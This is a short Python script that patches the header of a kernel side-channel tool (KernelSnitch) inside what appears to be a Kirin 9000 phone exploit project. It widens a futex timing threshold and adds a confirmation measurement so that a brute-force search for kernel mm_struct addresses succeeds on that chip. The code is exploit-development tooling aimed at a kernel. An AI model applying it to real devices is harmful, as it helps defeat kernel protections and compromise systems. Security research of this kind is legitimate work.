import re

p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\kernelsnitch\kernelsnitch.h'
s = open(p, encoding='utf-8').read()

# 1) shrink the futex mapping: the exploit only ever uses offsets < 0x10000000
s = s.replace('#define FUTEX_SZ (64ULL<<30)', '#define FUTEX_SZ (1ULL<<30)')
s = s.replace('#define FUTEX_MMAP_SZ (1ULL<<30)', '#define FUTEX_MMAP_SZ (1ULL<<30)')

# 2) threshold floor + confirmation for the collision search
old = """    size_t approx_time = MIN(__measure((size_t)&ks->futexes[0]), __measure((size_t)&ks->futexes[KS_PAGE_SIZE+8]));"""
new = """    size_t approx_time = MIN(__measure((size_t)&ks->futexes[0]), __measure((size_t)&ks->futexes[KS_PAGE_SIZE+8]));
    /* Kirin 9000: CNTVCT_EL0 resolution is ~0.5us, so an empty futex_wake
     * regularly reads as 0 ticks.  Without a floor the 10x threshold becomes
     * 0 and every noisy measurement is accepted as a "collision", which then
     * never matches any mm_struct candidate in the brute force. */
#ifndef KERNELSNITCH_APPROX_FLOOR
#define KERNELSNITCH_APPROX_FLOOR 100
#endif
    if (approx_time < KERNELSNITCH_APPROX_FLOOR)
        approx_time = KERNELSNITCH_APPROX_FLOOR;"""
assert old in s
s = s.replace(old, new)

old = """        ks->times[i] = __measure(futex_addr);
        if (ks->times[i] > (approx_time*KERNELSNITCH_THRESHOLD_MULT)) {"""
new = """        ks->times[i] = __measure(futex_addr);
        if (ks->times[i] > (approx_time*KERNELSNITCH_THRESHOLD_MULT) &&
            __measure(futex_addr) > (approx_time*KERNELSNITCH_THRESHOLD_MULT)) {"""
assert old in s
s = s.replace(old, new)

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('kernelsnitch.h patched')
